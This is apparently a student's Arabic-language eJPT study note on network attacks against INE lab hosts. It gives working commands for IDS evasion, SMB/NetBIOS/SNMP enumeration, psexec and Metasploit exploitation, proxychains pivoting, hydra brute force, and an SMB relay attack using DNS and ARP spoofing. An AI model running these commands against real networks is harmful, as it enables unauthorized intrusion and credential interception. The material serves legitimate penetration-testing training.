# eJPT - Course 6: Network-Based Attacks

#eJPT #network #smb #snmp #mitm #pivoting #pentest

---

## 📌 Overview

```
Course 6 Topics:
├── Firewall Detection & IDS Evasion (Recap)
├── SMB & NetBIOS Enumeration
│   └── Pivoting with Proxychains
├── SNMP Enumeration
└── SMB Relay Attack (MITM)
```

---

## 🛡️ Firewall Detection & IDS Evasion (Recap)

```bash
# كشف الـ Filtered Ports
nmap -Pn -sA -p445,3389 demo.ine.local

# تفتيت الـ Packets
nmap -Pn -sS -sV -p80,445,3389 -f demo.ine.local

# Decoy + Fragment + Data Length
nmap -Pn -sS -sV -p445,3389 -f --data-length 200 \
     -D 192.168.1.1,192.168.1.2 <Target_IP>

# إضافة -g 53 (يظهر كأن الـ scan جاي من DNS Server)
nmap -Pn -sS -sV -p445,3389 -f --data-length 200 -g 53 \
     -D 192.168.1.1,192.168.1.2 <Target_IP>
```

> للمراجعة الكاملة: [[eJPT - Course 2 - Footprinting & Scanning]]

---

## 🖧 SMB & NetBIOS Enumeration

### الخطوة 1: Nmap Scan مع Evasion
```bash
nmap -sS -sC -sV -F -f --data-length 200 -g 53 \
     -D 192.168.1.1,192.168.1.2 demo.ine.local
```

### الخطوة 2: NetBIOS Enumeration

#### الأداة الأولى: nbtscan
```bash
whatis nbtscan              # معلومات عن الأداة
nbtscan 10.4.30.0/24        # scan على range كامل
```

#### الأداة البديلة: nmblookup
```bash
nmblookup -A 10.4.30.139
```

#### بديل بـ Nmap Script
```bash
nmap -sU -sV -T4 --script=nbstat.nse -p139 -Pn -n demo.ine.local
```

---

### الخطوة 3: SMB Enumeration

```bash
# كشف SMB Version
nmap -p445 --script=smb-protocols demo.ine.local

# فحص SMB Security
nmap -p445 --script=smb-security-mode demo.ine.local

# Enum المستخدمين
nmap -p445 --script=smb-enum-users.nse demo.ine.local
```

> [!important] لو الـ version هو **SMBv1** → جرب **Anonymous Login** فوراً!
> ```bash
> smbclient -L demo.ine.local
> ```

### الخطوة 4: Exploitation بعد الحصول على Credentials

```bash
# بـ Python
psexec.py Administrator@<Target_IP> cmd.exe

# بـ Metasploit
use exploit/windows/smb/psexec
# set payload windows/x64/meterpreter/reverse_tcp
```

---

### 🔀 Pivoting عبر Proxychains

> بعد الاختراق، للوصول لـ Internal Network

```bash
# الخطوة 1: إضافة route للـ internal network
run autoroute -s 10.4.26.0/20

# الخطوة 2: فحص نسخة proxychains
cat /etc/proxychains.conf

# الخطوة 3: إعداد SOCKS في Metasploit
use auxiliary/server/socks_proxy
# set SRVPORT (نفس الـ port في proxychains.conf)
# set VERSION (نفس الـ version في proxychains.conf)
run

# الخطوة 4: Scan عبر proxychains
proxychains nmap -sT -p445 -Pn -sV demo1.ine.local

# الخطوة 5: Migrate لـ explorer.exe
migrate -N explorer.exe

# الخطوة 6: رؤية الـ File Shares للجهاز التاني
net view 10.2.22.53    # استخدم IP مش domain name
```

---

## 📡 SNMP Enumeration (UDP Port 161)

### الخطوة 1: كشف الـ Service
```bash
nmap -sU -p161 demo.ine.local
nmap -sU -p161 -sV --script=snmp-brute demo.ine.local
```

### الخطوة 2: Enumeration بـ snmpwalk
```bash
snmpwalk -v 1 -c public demo.ine.local
```

| Flag | المعنى |
|------|--------|
| `-v` | نسخة SNMP (من نتيجة nmap -sV) |
| `-c` | الـ community string (من snmp-brute) |

### الخطوة 3: Enumeration بكل الـ SNMP Scripts
```bash
nmap -sU -p161 --script=snmp-* demo.ine.local > snmp_info
```

### الخطوة 4: Brute-force بالـ Usernames المكتشفة
```bash
hydra -l administrator \
      -P /usr/share/metasploit-framework/data/wordlists/unix_passwords \
      smb://demo.ine.local
```

---

## 🔁 SMB Relay Attack (MITM)

> [!danger] هجوم MITM كامل بيخليك تعترض SMB Authentication

### المخطط العام
```
Client → (DNS Spoof) → Kali → (SMB Relay) → Target Server
```

### الخطوات بالترتيب

#### 1️⃣ إعداد SMB Relay في Metasploit
```bash
msfconsole
search smb_relay
use exploit/windows/smb/smb_relay

set SRVHOST <KALI_IP>
set LHOST   <KALI_IP>
set SMBHOST <TARGET_IP>
# لا تضغط exploit دلوقتي!
```

#### 2️⃣ DNS Spoofing
```bash
# إنشاء ملف الـ DNS المزيف
echo "<KALI_IP> *.sportsfoo.com" > dns

# تشغيل dnsspoof
dnsspoof -i eth1 -f dns
```

| Flag | المعنى |
|------|--------|
| `-i` | الـ interface بتاع Kali |
| `-f` | ملف الـ DNS المزيف |

#### 3️⃣ ARP Spoofing (MITM)
```bash
# تفعيل IPv4 Forwarding
echo 1 > /proc/sys/net/ipv4/ip_forward

# ARP Spoof في الاتجاهين
arpspoof -i eth1 -t <client_ip> <gateway_ip>
arpspoof -i eth1 -t <gateway_ip> <client_ip>
```

#### 4️⃣ تشغيل الـ Exploit
```bash
# ارجع لـ msfconsole واضغط exploit
exploit
# هتاخد session بعد ما الـ client يحاول يتصل بـ sportsfoo.com
```

---

## 🗂️ Quick Reference - أهم الأدوات

| الهجوم / المهمة | الأداة |
|----------------|--------|
| NetBIOS Scan | `nbtscan` / `nmblookup` |
| SMB Version | `nmap --script=smb-protocols` |
| SMB User Enum | `nmap --script=smb-enum-users.nse` |
| SNMP Enum | `snmpwalk` + `nmap --script=snmp-*` |
| Pivoting | `autoroute` + `proxychains` |
| DNS Spoofing | `dnsspoof` |
| ARP Spoofing | `arpspoof` |
| SMB Relay | `exploit/windows/smb/smb_relay` |

---

## 🔗 Related Notes

- [[eJPT - Course 2 - Footprinting & Scanning]]
- [[eJPT - Course 3 - Enumeration]]
- [[eJPT - Course 5 - Windows Attacks]]
- [[Metasploit Basics]]
- [[Pivoting & Tunneling]]

---

*Last Updated: 2025 | Source: eJPT Course 6 Notes*
